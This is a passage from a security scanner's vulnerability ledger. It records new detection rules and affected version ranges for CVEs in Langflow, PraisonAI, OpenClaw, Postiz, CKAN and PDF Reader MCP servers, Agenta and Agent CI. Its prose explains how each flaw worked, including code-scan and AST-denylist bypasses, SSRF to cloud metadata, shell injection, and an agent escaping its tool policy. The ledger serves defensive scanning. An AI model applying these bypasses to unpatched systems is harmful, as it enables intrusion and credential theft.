and 2026-12-04 did. Three were traced to a commit and three were not. Each claim is measured on a
firing fixture and a negative one (tests/test_cve_batch_2026_12_06_langflow.py).

### CVE-2026-128876 (#1319): new pin 2026-12-05

**`AAK-MCP-LANGFLOW-CVE-2026-128876-001` (HIGH, CWE-284): an MCP tool listing ran a stored
flow's custom component code before the administrator-only check.** IBM's record: to build each
tool's schema, the tool-listing interface instantiated a flow's stored components before it
checked administrator rights, so a signed-in user without them stored a flow with custom code,
asked for the tool list and ran that code in the server process.

Read at the release tags: `handle_list_tools` builds each schema with `json_schema_from_flow`,
whose `_get_flow_input_nodes` builds the flow's graph. At v1.12.5 that instantiates every
component, which evaluates the stored code; v1.12.6, v1.12.8 and v1.13.0 pass
`instantiate_components=False` (9652930d, Langflow PR 15660 of 8 Oct, merged for 1.12.6, whose
description names `tools/list` and the A2A agent card). v1.13.1 adds only a test of the signed-in
global and project listings (47d3d0e1, Langflow PR 16047, which says the runtime fix was already
on the release branch). By the code, then, 1.12.6 and 1.13.0 are fixed; IBM names them, and its
bulletin says some of its issues were first fixed in 1.12.6. The MCP server, whose listing calls
`json_schema_from_flow`, is absent at v1.1.1 and present at 1.1.2.

9652930d is the commit the 2026-12-04 section traced CVE-2026-128867's tool call to: one helper
served the listing and the tool call's argument mapping, and fixing it fixed both. The record is
not disposed as covered by `AAK-MCP-LANGFLOW-CVE-2026-128867-001` all the same: IBM records two
requests with different weaknesses (CWE-284 here, CWE-94 there), and each record of the bulletin
has its own rule, so this one does too, with the same range. Its limitation names the tool-call
rule, which fires on every release this one does.

### CVE-2026-122088 and CVE-2026-127067 (#1322, #1324): new pins 2026-12-05

**`AAK-LANGFLOW-CVE-2026-122088-001` (HIGH, CWE-95): an expression evaluated from a string got
past the assistant's code scan.** Read at the tags: the scan the assistant runs over the components
it generates (`agentic/helpers/code_security.py`, absent at v1.8.4, present from v1.9.0) let a
component call pandas' `DataFrame.eval`, `DataFrame.query` and `pandas.eval`, which evaluate an
expression held in a string the scan cannot see, at v1.12.8 and v1.13.0, whose copies of the file
are identical. 5202739f (Langflow PR 16055, "block assistant expression evaluation bypasses", 30
Oct) refuses them in v1.13.1, and v1.12.9 and v1.12.10 ship the same file. IBM names no commit;
the match is the record's wording. 1.13.1rc0 and rc1 were uploaded before that commit and read as
1.13.1, so they are not reported. Not an MCP surface.

**`AAK-LANGFLOW-CVE-2026-127067-001` (HIGH, CWE-639): flow files and user uploads shared one
storage namespace.** Read at the tags: v1.13.0 stores a flow's attachments under `str(flow.id)`
and a user's uploads under `str(current_user.id)`, and lets a caller choose a new flow's id, so a
flow created with another user's id reached that user's uploads through the flow file routes and
the MCP resource reads. 9567e202 (Langflow PR 15982, 25 Oct) stores them under `flow-` and `user-`
prefixes in v1.13.1, refuses a new flow id equal to a user's and reads an old flow folder only
where no user has its id. The 1.12.9 backport (Langflow PR 16119) lists it among its deferred
changes and says the storage concern still applies, and v1.12.9 and v1.12.10 still name both
folders by the bare id, so there IBM's range and the code agree. The per-user upload store
(`api/v2/files.py`) is absent at 1.1.4 and present at 1.2.0; the releases below it are reported.
IBM's record names no MCP surface, so the rule is not named for one.

### CVE-2026-120069, CVE-2026-120601 and CVE-2026-127065 (#1320, #1321, #1323): new pins 2026-12-05, not traced to a commit

**`AAK-LANGFLOW-CVE-2026-120069-001` (HIGH, CWE-693): code-as-data patterns got past an AST
denylist.** Between the v1.13.0 and v1.13.1 tags the assistant's denylist changes in four
commits: 2d058f46 (decorators and metaclasses), 4ecbc5e0 and 3680c551 (`inspect`, `linecache`,
`fileinput` and their re-exports) and 5202739f (expression evaluators, and reflective callables
kept in lists, dicts and helpers). The bulletin has three other records about AST checks,
CVE-2026-115550 and CVE-2026-122088 among them, and which commit answers this record was not
established, so the limitation says the range was not checked against the code. Not an MCP
surface.

**`AAK-LANGFLOW-CVE-2026-120601-001` (HIGH, CWE-78): improperly validated input let a signed-in
user run commands with elevated privileges.** The bulletin has a second OS-command record, at
normal user privileges and CVSS 6.3. Of the shipped code that changed between the tags, the only
part that starts a process is the MCP stdio launcher: 0883e776 (Langflow PR 15946) re-checks an
MCP stdio server's arguments for shell syntax once HTTP headers are inserted, when a shell wrapper
or a Windows batch launcher will read them. Whether it answers this record, the other one or
neither was not established. IBM's record names no MCP surface, so the rule carries no MCP Top 10
id and is not named for one; its limitation says where the candidate change is.

**`AAK-LANGFLOW-CVE-2026-127065-001` (HIGH, CWE-94): improper neutralization of special elements
used in code.** The record names no component, and the fix was not traced to one of the 34
commits between the tags. It is not taken as a duplicate of CVE-2026-115550, whose wording opens
the same way but adds an in-process sandbox escape and scores 9.9 with a changed scope; nothing
ties the two to one flaw.

None of the six joins an existing rule: they are other flaws than the 2026-12-03 and 2026-12-04
records, and `AAK-MCP-LANGFLOW-CVE-2026-12940-001` keeps its 1.13.0 floor, so 1.13.0 fires the six
new rules and every release from 1.0.0 below 1.13.0 fires all thirteen Langflow rules. Each rule
takes IBM's range, so 1.12.9 and 1.12.10, cut from the 1.12 branch with most of the 1.13.1 fixes
backported (Langflow PR 16119, with 5202739f, 0883e776 and the four denylist commits, without
9567e202), are reported; where the code says otherwise, the limitation says so. A 1.13.0
pre-release reads as 1.13.0 and is reported; a 1.13.1 release candidate reads as 1.13.1 and is
not. `latest` was 1.13.5 on 2026-12-05, so the rows need a stated version, as the 1.13.1 rows
before them do. The records map to `langflow` through the package map, so after `aak update`
`AAK-KNOWN-VULN-001` reports them up to 1.13.0 and stands down on the line each pin reports,
measured. No record names `langflow-base` or `lfx`, and the `langflowai/langflow` image is not
read, as before. The bulletin's seventeen other records are not ledgered yet; this section names
none of them, since the watcher skips any id the ledger names.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-128876 | 8.8 | `langflow` (PyPI) | **New pin** `AAK-MCP-LANGFLOW-CVE-2026-128876-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range; read at the tags, the listing is fixed from 1.12.6 and in 1.13.0 (9652930d, the tool-call fix of 2026-12-04), which the limitation states. A stated version required. | #1319 |
| CVE-2026-120069 | 8.8 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-120069-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range, not traced to one of the four AST-denylist commits; fixed in 1.13.1. A stated version required. Not an MCP surface. | #1320 |
| CVE-2026-120601 | 8.8 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-120601-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range, not traced to a commit; fixed in 1.13.1. A stated version required. | #1321 |
| CVE-2026-122088 | 8.8 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-122088-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range; fixed in 1.13.1 (5202739f, read at the tags, matched by wording) and backported to 1.12.9. A stated version required. Not an MCP surface. | #1322 |
| CVE-2026-127065 | 8.8 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-127065-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range, not traced to a commit; fixed in 1.13.1. A stated version required. | #1323 |
| CVE-2026-127067 | 8.8 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-127067-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range; fixed in 1.13.1 (9567e202, read at the tags) and not backported, so 1.12.9 and 1.12.10 are affected by the code too. A stated version required. | #1324 |

## 2026-12-05 (v0.6.39): #1317, #1318, #1325 and #1326, PraisonAI, AIDB, OpenClaw and Postiz, 3 new rules

The watcher filed these four on 4 and 5 Dec. Each is read here on 2026-12-05 against NVD's API
record (saved unedited under tests/fixtures/nvd_cna), its CVE record, the vendor's advisory and
what ships: PraisonAI's wheels and npm tarballs, OpenClaw's source at its release tags and its npm
tarballs, AIDB's rule of 0.6.38, and Postiz's source at its release tags and the tags of its GHCR
image. Three get new rules, and AIDB's was covered in 0.6.38 and lacked only its row here. Each
claim is measured with the scanner on a firing fixture and a negative one
(tests/test_cve_batch_2026_12_05_watcher.py).

### CVE-2026-145055 (#1317): new pin 2026-12-05

**PraisonAI gets `AAK-MCP-PRAISONAI-CVE-2026-145055-001`, CRITICAL, with a row for each of the
nine packages the record names: PyPI `praisonai` below 4.8.0, `praisonaiagents` below 1.8.0,
`praisonai-code`, `praisonai-bot`, `praisonai-mcp`, `praisonai-sandbox`, `praisonai-browser` and
`praisonai-deploy` below 0.2.0, and npm `praisonai` below 1.8.0.** VulnCheck's record and the
vendor's GHSA-9426-q567-pc36 (19 Nov) describe 4.8.0 as a hardening release over eight areas:
built-in servers bound every interface or took requests with no token, file helpers were not
confined to the working folder, URL-reading paths skipped the private-address check, and a
project's config file could start MCP servers or load tool code (CVSS 3.1 9.8; the record gives
CWE-22, the advisory eleven CWEs). Both give each package's range from its first release, with no
other bound.

Read in the wheels and tarballs, each package's last affected release against its fix:
praisonaiagents 1.7.24's `launch_tools_mcp_server` hands 0.0.0.0 to its SSE server and its A2A
`serve` defaults to 0.0.0.0, while 1.8.0 binds 127.0.0.1 by default and its new `require_bind_token`
refuses a wider bind with no token, or mints one; praisonai-mcp 0.2.0, against 0.1.26, confines
its tools' file paths and sends OAuth metadata fetches through `safe_fetch`, and its first
release, 0.1.0, bound SSE to 0.0.0.0; praisonai-code 0.2.0 drops MCP servers and trust settings
from a project config file; praisonai-bot, -browser, -sandbox and -deploy 0.2.0 add the bind
guard, the address check, working-folder confinement and input validation; npm `praisonai` 1.7.4
starts `MCPServer.startHttp` on every interface and checks a token only when one is set, and
1.8.0 binds 127.0.0.1 and refuses a wider bind without one. The lower bound was not checked
release by release; the rows take the record's.

It is a rule of its own. The floor the watcher named, `AAK-MCP-PRAISONAI-TS-CVE-2026-57139-001`
(npm below 1.7.2), is another flaw with another fix, and so are the PyPI rows
`AAK-MCP-PRAISONAI-CVE-2026-61427-001` (below 4.6.78) and `AAK-PRAISONAI-CVE-2026-61438-001`
(presence-only from 4.6.78); all three stay, and 61438 still fires on 4.8.x, since
`job_workflow.py` is byte-identical in praisonai-code 0.1.23 and 0.2.0. Each `latest` is fixed
(4.8.7, 1.8.8, 0.2.6 and npm 1.8.0), so a stated version is required. npm also has
`praisonaiagents` 1.0.0 from the same maintainer, which the record does not name, so that row is
PyPI only; 4.8.0 also requires `praisonai-train` 0.2.0, which the record does not name either and
which is not read. The record maps each package by its packageURL, so after `aak update`
`AAK-KNOWN-VULN-001` reports them too and stands down on the line each row reports, measured.

### CVE-2026-145077 (#1325): new pin 2026-12-05

**OpenClaw gets `AAK-OPENCLAW-CVE-2026-145077-001`: npm `openclaw` from 2026.9.2 below 2026.10.33
and from 2026.11.1 below 2026.11.4, HIGH.** GHSA-pw3x-g8v8-fvj2 (19 Nov): the `openclaw` tool,
through which a regular agent asks the OpenClaw system agent for config, channel, plugin and agent
changes, applied persistent changes with no approval even when tool policy denied the agent
execution and file writes, so a restricted agent could turn on host command execution (CVSS 3.1
8.8, CWE-863). The record and the advisory give both ranges: 2026.11.4 is the stable fix and
2026.10.33 the extended-stable one.

Read at the tags and in the npm tarballs: `src/agents/tools/openclaw-delegate-tool.ts` at
v2026.9.1, as at v2026.8.35, tells the model that changes need human approval; v2026.9.2 adds
`fullPermission`, inferred from the run's exec defaults, under which Full Access applies permitted
changes without asking; v2026.9.37, v2026.10.10 and v2026.11.3 still have it; v2026.10.33 and
v2026.11.4 carry one file, which re-reads the run's authority at each call and adds
`tools.openclaw.autoApproveChanges` (3768440300, "live delegated-change authority", on the
2026.11.4 line). The 2026.9.1, 2026.9.2, 2026.11.3 and 2026.11.4 tarballs agree. The code
matches the record's ranges, with one gap the reader cannot close: 2026.11.5-beta.1 and -beta.2
were cut before the fix and lack it, and read as 2026.11.5, past the range; -beta.3 has it.

One row carries both ranges: floor 2026.10.33 from 2026.9.2, and 2026.11.1 below 2026.11.4 as an
`also` span, as the n8n row does. Not an MCP surface, so the id drops `MCP-`. The older OpenClaw
rows stay: `AAK-MCP-OPENCLAW-CVE-2026-102807-001` (2026.7.2 below 2026.9.4, the floor the watcher
named) is another flaw, MEDIUM, and fires beside this rule on 2026.9.2 and 2026.9.3. `latest` is
2026.12.3 and `extended-stable` 2026.10.35, so a stated version is required. The PyPI `openclaw`
is the cmdop installer and is not read. The record maps by its packageURL, so after `aak update`
`AAK-KNOWN-VULN-001` reports it too and stands down on the line this rule reports, measured.

### CVE-2026-141488 (#1318): covered since 0.6.38

**`AAK-MCP-AIDB-CVE-2026-141488-001` (CRITICAL), shipped in 0.6.38 by #1309, already reports it:
EDB's AIDB extension from 7.7.0 below 7.9.0.** The watcher filed it because this ledger had no
row for it: #1309 added the rule, named the CVE in the class rules `AAK-MCP-DB-LOGIN-AUTH-001`
and `AAK-PG-HBA-NOPASS-001` and in CHANGELOG.md, and the watcher's dedup reads only this file,
its state file and the cve-response issues. NVD published the record on 4 Dec, after the rule,
and its keyword feed matched "MCP". The record (EDB's CNA, CVSS 4.0 9.2, CWE-305) gives AIDB 7.7.0
below 7.9.0 and Agent Factory for AWS Marketplace 1.0 below 1.4, the rule's range and its stated
limitation, as EDB's advisory of 3 Dec does; the rule's fixtures still fire at 7.8.0 and not at
7.9.0. The record names no package, so `aak update` adds nothing for it. Every other CVE id the
pin tables and the rule registry gained in 0.6.37 and 0.6.38 is in this ledger, so no other row
is added.

### CVE-2026-141281 (#1326): new image pin 2026-12-05

**Postiz gets `AAK-MCP-POSTIZ-CVE-2026-141281-001`: the image `ghcr.io/gitroomhq/postiz-app` from
v1.65.1 below v2.26.1, HIGH.** PSA-2026-AD91TP (Postiz's advisory on GAdvisory, 1 Dec): Postiz sent
a post, with the channel's stored WordPress user name and application password, to a REST path
built from the post type in the post's settings, unencoded and unchecked, so a member who can post
to the channel, a holder of the organization's API key, an approved app or the MCP tools reached
other routes of the site, such as the one that creates users (CVSS 3.1 8.5, CWE-74, CWE-441). The
record gives postiz-app 1.65.1 below 2.26.1. The flaw is in the WordPress provider, which every
caller shares. The record names the MCP tools as an attacker path, which is what separates it from
NocoDB and Vikunja; a newer ruling beats the 2026-11-11 out-of-scope line, as the 2026-11-25 queue
note recorded.

Read at the tags: v1.65.0 posted to a fixed cms.postiz.com host; v1.65.1 builds the path from the
setting, and v2.26.0 still does; 12e34e52, in v2.26.1, changes only `wordpress.provider.ts` and its
`WordpressDto`, which now check the type against the site's post types. The MCP tools reach the
setting from v2.8.0, whose MCP server serves the Postiz agent's tools and whose
`integration.schedule.post.ts` passes a post's provider settings; from v1.65.1 to v2.7.0 the MCP
schedule tool set none. The row takes the record's range all the same, and the limitation says
where the MCP reach starts.

GHCR tags each release `vX.Y.Z` with `-amd64` and `-arm64` builds, which read as their release.
`latest` was the v2.26.1 digest on 2026-12-05 and is not judged; the vendor's compose file runs
it. The `main` tags (built 2025-04-14) and 110 timestamp tags (2024-09-10 to 2025-01-06) predate
v1.65.1, so none maps to a release in the range; `ALPHA-0.1.0` (built 2025-07-27) falls inside it
and states no version, a stated limitation. npm's `postiz` is the CLI client
(gitroomhq/postiz-agent), not the server, and is not read. The record names no package, so `aak
update` adds nothing for it.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-145055 | 9.8 | `praisonai`, `praisonaiagents`, `praisonai-code`, `praisonai-bot`, `praisonai-mcp`, `praisonai-sandbox`, `praisonai-browser`, `praisonai-deploy` (PyPI), `praisonai` (npm) | **New pin** `AAK-MCP-PRAISONAI-CVE-2026-145055-001` (CRITICAL): each package from its first release below its fix, 4.8.0, 1.8.0, 0.2.0 and npm 1.8.0, a row each, read in the wheels and tarballs. A stated version required. | #1317 |
| CVE-2026-141488 | 9.2 (4.0) | AIDB (`edb-endpoints`) | **Covered** by `AAK-MCP-AIDB-CVE-2026-141488-001` (CRITICAL), shipped in 0.6.38 (#1309): 7.7.0 below 7.9.0. The row this ledger lacked. | #1318 |
| CVE-2026-145077 | 8.8 | `openclaw` (npm) | **New pin** `AAK-OPENCLAW-CVE-2026-145077-001` (HIGH): 2026.9.2 below 2026.10.33 and 2026.11.1 below 2026.11.4, read at the tags. A stated version required. Not an MCP surface. | #1325 |
| CVE-2026-141281 | 8.5 | Postiz (`ghcr.io/gitroomhq/postiz-app`) | **New image pin** `AAK-MCP-POSTIZ-CVE-2026-141281-001` (HIGH): tags from v1.65.1 below v2.26.1, `-amd64` and `-arm64` builds included, read at the tags; the record names the MCP tools as a way in. | #1326 |

CVSS is NVD's CVSS 3.1 score where it has one, and EDB's CVSS 4.0 score for CVE-2026-141488,
which has no other.

## 2026-12-04 (v0.6.38): #1310 to #1314, three Langflow records of IBM's bulletin, the CKAN MCP Server and PDF Reader MCP, 5 new rules

The watcher filed these five on 4 Dec. Each is read here on 2026-12-04 against NVD's API record,
its CVE record, IBM's bulletin 7297616 or the vendor's GitHub advisory, and what ships: Langflow's
source at its release tags and its PyPI releases, and the CKAN MCP Server's and PDF Reader MCP's
npm tarballs. NVD's records are saved unedited under tests/fixtures/nvd_cna. Each claim is
measured with the scanner on a firing fixture and a negative one
(tests/test_cve_batch_2026_12_04_watcher.py).

### CVE-2026-115550, CVE-2026-115555 and CVE-2026-128867 (#1310, #1311, #1314): new pins 2026-12-04

**Langflow gets three more rules, one per record: PyPI `langflow` from 1.0.0 below 1.13.1.** All
three are in IBM's bulletin 7297616 of 20 Nov, the one behind the three rules of 2026-12-03, which
gives Langflow OSS 1.0.0 through 1.13.0 for every record it lists and 1.13.1 as the fix; NVD
published them on 3 Dec. `AAK-LANGFLOW-CVE-2026-115550-001` (CRITICAL, CVSS 3.1 9.9, CWE-94): an
AST filter bypass escapes the in-process sandbox and runs code on the server.
`AAK-LANGFLOW-CVE-2026-115555-001` (CRITICAL, 9.9, CWE-94): code generation during the import of
arbitrary Python modules. `AAK-MCP-LANGFLOW-CVE-2026-128867-001` (HIGH, 8.8, CWE-94): the MCP
tool-call interface built the stored flow, running its custom component code, before the
administrator-only check, so a user without administrator rights ran code by adding an unexpected
argument to a tool call. The first two are not MCP surfaces.

Read at the release tags. For CVE-2026-115555, the Python REPL components pass each name in their
Global Imports field to `importlib.import_module` in the server process unless a sandbox backend is
configured, at 1.0.0 (`PythonREPLTool`), v1.12.8 and v1.13.0, so a module's import-time code runs
on the host; v1.13.1 (e533bf92, Langflow PR 15945) and v1.12.9, which backports it, import only
`math`, `json` and `statistics` in-process. For CVE-2026-128867, `handle_call_tool` maps arguments
beyond `input_value` and `session_id` with `get_flow_input_tweaks` before the run that applies the
policy; at v1.12.5 that mapping builds the flow's graph with every component instantiated, which
runs the stored code, while v1.12.6 and v1.13.0 build it uninstantiated (9652930d, Langflow PR
15660) and v1.13.1 adds a test of the path (Langflow PR 16046). By the code, then, 1.13.0 is not
affected; IBM names it, and its bulletin says some of its issues were first fixed in 1.11.2, 1.12.6,
1.12.7 or 1.13.0. CVE-2026-115550 was not traced to one commit: between the v1.13.0 and v1.13.1
tags, four commits tighten the AST checks in the assistant's `agentic/helpers/code_security.py`.
1.13.2 adds a class-pattern check to that checker and the Python REPL's (e00319ce), which no record
names yet.

The rows take IBM's range, as the 2026-12-03 rows did, and each limitation says where the code
differs: releases without these features are reported, and so are 1.12.9 and 1.12.10, cut from
the 1.12 branch with the 1.13.1 fixes backported. A 1.13.0 pre-release reads as 1.13.0 and is
reported; the 1.13.1 release candidates read as 1.13.1 and are not. None of the three joins an
existing rule. `AAK-MCP-LANGFLOW-CVE-2026-12940-001` keeps its 1.13.0 floor: these are other flaws
with another fix, so 1.13.0, which passes it, fires the new rules. The three rules of 2026-12-03
share the range but are other flaws, two of them in a lower band. `latest` was 1.13.5, so the new
rows need a stated version. The records map to `langflow` through the package map, so after `aak
update` `AAK-KNOWN-VULN-001` reports them up to 1.13.0 and stands down on the line each pin
reports, measured. No record names `langflow-base` or `lfx`, which ships the fixed Python REPL
module, and the `langflowai/langflow` image is not read, as before.

### CVE-2026-76812 (#1312): new pin 2026-12-04

**The CKAN MCP Server gets `AAK-MCP-CKAN-CVE-2026-76812-001`: npm `@aborruso/ckan-mcp-server` from
0.4.66 below 0.4.112, CRITICAL.** GHSA-vmrr-v4xp-42cx: `sparql_query` sends a caller's SPARQL query
to the endpoint the caller names, and `querySparqlEndpoint` checked only the first host before
calling `fetch`, which follows redirects, so an endpoint that redirects to 169.254.169.254 had the
server fetch the instance metadata, IAM credentials included on IMDSv1, and return it. The HTTP
transport, which the project's compose file publishes, served `/mcp` with no authentication, so
anyone who reached the port could do it (CVSS 3.1 9.3, CWE-918, CWE-306, CWE-200). The record and
the advisory give below 0.4.110 and no lower bound.

Read in the npm tarballs: 0.4.65 has no `sparql_query`; 0.4.66 adds it, HTTPS-only with no host
check; 0.4.108 checks the first host (`validateServerUrl`, `assertHostnameResolvesSafe`) and still
follows redirects; 0.4.112 routes its fetches through `safeFetch`, which follows redirects by hand
and checks every hop, and binds the HTTP transport to 127.0.0.1. The vendor's log in the tarball
puts that fix in 0.4.110, but npm has no 0.4.109 to 0.4.111 and the git tags go from v0.4.108 to
v0.4.112, so the floor is 0.4.112, the first release that carries it, and the row starts where the
tool arrives.

The two older rows stay. `AAK-MCP-CKAN-CVE-2026-73846-001` already reports every release below
0.4.112, unversioned ones too, for the cache-key collision, the prefix-only MQA host check and the
reflected errors, and carries CVE-2026-61612, a guard bypass fixed in 0.4.108;
`AAK-MCP-CKAN-CVE-2026-92146-001` reports below 0.4.119 for IPv6 forms of internal addresses. Both
are MEDIUM and other flaws, so this record, CRITICAL, gets its own rule rather than raising either.
`latest` was 0.4.147, so a version must be stated. The record names the GitHub project alone, so
`aak update` adds nothing for it. PyPI's `ckan-mcp-server` is ondics' 0.0.1, another project.

### CVE-2026-75519 (#1313): new pin 2026-12-04

**PDF Reader MCP gets `AAK-MCP-PDFREADER-CVE-2026-75519-001`: npm `@sylphx/pdf-reader-mcp` below
2.4.1 and every release of `@sylphlab/pdf-reader-mcp`, HIGH.** GHSA-34gp-w56h-r2mv: `read_pdf`
passed a URL source to PDF.js as given, so a caller, or a prompt steering one, reached internal HTTP
services and cloud metadata, followed redirects to private hosts and read local PDFs over
`file://`, past the path confinement (CVSS 4.0 8.8, CWE-918). The record calls the product anymd,
its name since 7.0.0; the advisory names both npm scopes below 2.4.1.

Read in the npm tarballs: `@sylphlab/pdf-reader-mcp` 0.3.11 and 0.3.23 and `@sylphx/pdf-reader-mcp`
1.0.0, 2.0.0, 2.1.0, 2.2.0, 2.3.0 and 2.3.1 pass the URL as given; 2.4.0 refuses schemes other than
http and https and checks an optional host allowlist that admits every host unless one is set;
2.4.1 (anymd PR 280) fetches the URL itself, refuses private and loopback addresses and checks
every redirect. `@sylphlab/pdf-reader-mcp` is the project's first scope, from the same maintainer:
ten releases, 0.3.11 to 0.3.23, all of 7 Apr 2025, not deprecated, with 0.3.23 as `latest`, so its
row reports an unversioned reference. `@sylphx/pdf-reader-mcp`'s `latest` is 8.5.19, an alias that
runs `@sylphx/anymd`, so its row needs a stated version. `@sylphx/anymd` starts at 7.0.0, after the
fix; npm's `anymd` is another project (1qh), and so is PyPI's `pdf-reader-mcp` (zixma13).

The two older rules stay: `AAK-MCP-PDFREADER-CVE-2026-62264-001` (2.2.0 below 3.0.1, the HTTP
transport's unchecked API key) is another flaw, and `AAK-MCP-PDFREADER-CVE-2026-138030-001` (the
DNS-rebinding gap in the check 2.4.1 adds) starts where this rule stops; its limitation now names
this rule. The record names the product alone and OSV's record holds only a git range, so `aak
update` adds nothing for it.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-115550 | 9.9 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-115550-001` (CRITICAL): 1.0.0 up to 1.13.0, IBM's range, not traced to a commit; fixed in 1.13.1. A stated version required. Not an MCP surface. | #1310 |
| CVE-2026-115555 | 9.9 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-115555-001` (CRITICAL): 1.0.0 up to 1.13.0, IBM's range; fixed in 1.13.1 (e533bf92, read at the tags). A stated version required. Not an MCP surface. | #1311 |
| CVE-2026-76812 | 9.3 | `@aborruso/ckan-mcp-server` (npm) | **New pin** `AAK-MCP-CKAN-CVE-2026-76812-001` (CRITICAL): 0.4.66, where `sparql_query` arrives, up to 0.4.108, read in the tarballs; the advisory's fix, 0.4.110, was never published, so the floor is 0.4.112. A stated version required. | #1312 |
| CVE-2026-75519 | 8.8 (4.0) | `@sylphx/pdf-reader-mcp`, `@sylphlab/pdf-reader-mcp` (npm) | **New pin** `AAK-MCP-PDFREADER-CVE-2026-75519-001` (HIGH): below 2.4.1, read in the tarballs, and every release of the first scope, whose newest is 0.3.23. A stated version required for `@sylphx`, whose `latest` is an alias. | #1313 |
| CVE-2026-128867 | 8.8 | `langflow` (PyPI) | **New pin** `AAK-MCP-LANGFLOW-CVE-2026-128867-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range; read at the tags, the code is fixed from 1.12.6 and in 1.13.0, which the limitation states. A stated version required. | #1314 |

CVSS is NVD's CVSS 3.1 score where it has one, and the GitHub CNA's CVSS 4.0 score for
CVE-2026-75519, which has no other.

## 2026-12-04 (v0.6.38): agent and MCP records of 3 and 4 Dec, 5 new rules, one record joined to the Agent Zero rule and two out of scope

Eight records published on 3 and 4 Dec, none filed by the watcher, read on 2026-12-04 against
NVD's API record (saved unedited under tests/fixtures/nvd_cna), the CVE record's affected data,
the vendors' advisories and what ships: AgentCrew's and LangBot's wheels, Agent CI's npm
tarballs, Agenta's and Agent Zero's source at their git tags, and the tags on Docker Hub and
GHCR. Five get new rules, one joins the Agent Zero rule of 2026-12-02, and OpenBMB's two are out
of scope. Where a range below differs from the record's, the section says why. Each claim is
measured with the scanner in tests/test_cve_batch_2026_12_04_agents.py.

### CVE-2026-144453 (not filed): new pin 2026-12-04

**AgentCrew gets `AAK-MCP-AGENTCREW-CVE-2026-144453-001`: PyPI `agentcrew-ai` from 0.6.11
below 0.25.1, and the image `daltonnyx/agentcrew` at the same tags, MEDIUM.** AgentCrew is a
multi-agent chat client that connects to MCP servers. When it lists a server's tools,
`MCPService._format_tool_definition` expands each tool's `inputSchema` with jsonref's
`replace_refs` and its default loader, so a `$ref` the server writes makes the client fetch that
URL or open that local file, with no prompt, and merges the result into the tool's schema
(CVSS 3.1 6.5, CWE-918, AgentCrew issue 53). VulnCheck's record names `pkg:pypi/agentcrew-ai`
below 0.25.1. Read in the wheels: 0.6.10 has no jsonref; 0.6.11 and 0.6.11.post1 expand
references for the GitHub Copilot provider only, and 0.6.11.post2 to 0.25.0 for every provider;
0.25.1 (9b566e7e)
refuses a reference that leaves the schema and passes a loader that loads nothing. So the row
starts at 0.6.11, where the record starts at 0. `latest` was 0.25.1, so a version must be
stated. The project's docker/DOCKER.md runs Docker Hub's `daltonnyx/agentcrew`, tagged `vX.Y.Z`
and `X.Y.Z` from v0.6.7, whose `latest` was the 0.25.1 digest, so the same rule reads its tags.
PyPI's `agentcrew` is agentcrew.org's 0.1.0, another project, and npm has neither name. After
`aak update` the feed reports the record's range at MEDIUM and stands down where the pin
reports, so 0.6.10 and earlier are reported there alone; measured. The code shape, a tool
schema's references resolved by a loader that fetches, is `AAK-MCP-TOOL-SCHEMA-REF-FETCH-001`.

### CVE-2026-142652 (not filed): new image pin 2026-12-04

**Agenta gets `AAK-AGENTA-CVE-2026-142652-001`: the image `ghcr.io/agenta-ai/agenta-api` from
v0.49.0 below v0.122.5, HIGH.** The full-text `content` filter of `POST /api/spans/query` wrote
the search term into the `websearch_to_tsquery` call as text, so a user who can view spans in
one project reads every project's and tenant's traces through boolean or timing conditions;
users, API keys and secrets sit in a database the query does not reach (CVSS 3.1 7.7, CWE-89,
GHSA-96p7-33vc-xgf2). The record names the product, below 0.122.5. Read in
`api/oss/src/dbs/postgres/tracing/utils.py` at the git tags: v0.48.0 has no full-text filter;
v0.49.0 adds `_handle_fts_field` with the term interpolated, and the `/spans/query` route;
v0.122.4 is the same; v0.122.5 (345d6d3e, Agenta PR 7529) binds it.

The flaw is in the API server, which ships as that image, built from a Dockerfile that copies
`api/oss`. PyPI's `agenta` is the SDK, and its 0.122.4 wheel carries no API code, so a pin on
that name would report the wrong artifact. GHCR has the API tagged `vX.Y.Z` from v0.44.0, without the
`v` from 0.62.1 to 0.81.1, and `latest` was the v0.133.0 digest. The vendor's compose files name the tag
through `AGENTA_API_IMAGE_TAG`, which states no version, so a deployment is reported only where
the tag is written out. The enterprise image is not public. Agenta is an LLMOps platform for
agents, and this is its own tracing API, not an MCP surface, as with the AutoGPT Platform image
rules. The record names no package coordinate, so `aak update` adds nothing for it.

### CVE-2026-77418 (not filed): new pin 2026-12-04

**Agent CI gets `AAK-AGENTCI-CVE-2026-77418-001`: npm `dtu-github-actions` and
`@redwoodjs/agent-ci` from 0.8.0 below 0.17.0, HIGH.** Agent CI (redwoodjs/local-ci) runs a
repository's GitHub Actions workflows on the developer's machine, for the developer or a coding
agent, by serving the API the official runner calls from a local server, `dtu-github-actions`.
Its compare route passed the two refs of `basehead` to `execSync` in a `git diff` command line,
so anything that reaches the server while a run is active, an untrusted job's container
included, runs a command as the user (CVSS 3.1 8.8, CWE-78, GHSA-pjxq-wxv9-26gv). The advisory
names `dtu-github-actions` from 0.8.1 up to 0.16.2, fixed in 0.17.0; the record names the product
`agent-ci`.

Both names point their registry `repository` at redwoodjs/local-ci, and
`@redwoodjs/agent-ci` X depends on `dtu-github-actions` X exactly from 0.8.0 to 0.17.1, so the
row names both. Read in the tarballs: 0.7.1 has no compare route; 0.8.0 adds it, and its
`dist/` is byte-identical to 0.8.1's, so the row starts at 0.8.0, a release the advisory leaves
out; 0.16.2 is the same; 0.17.0 checks both refs with `git rev-parse --verify --end-of-options`
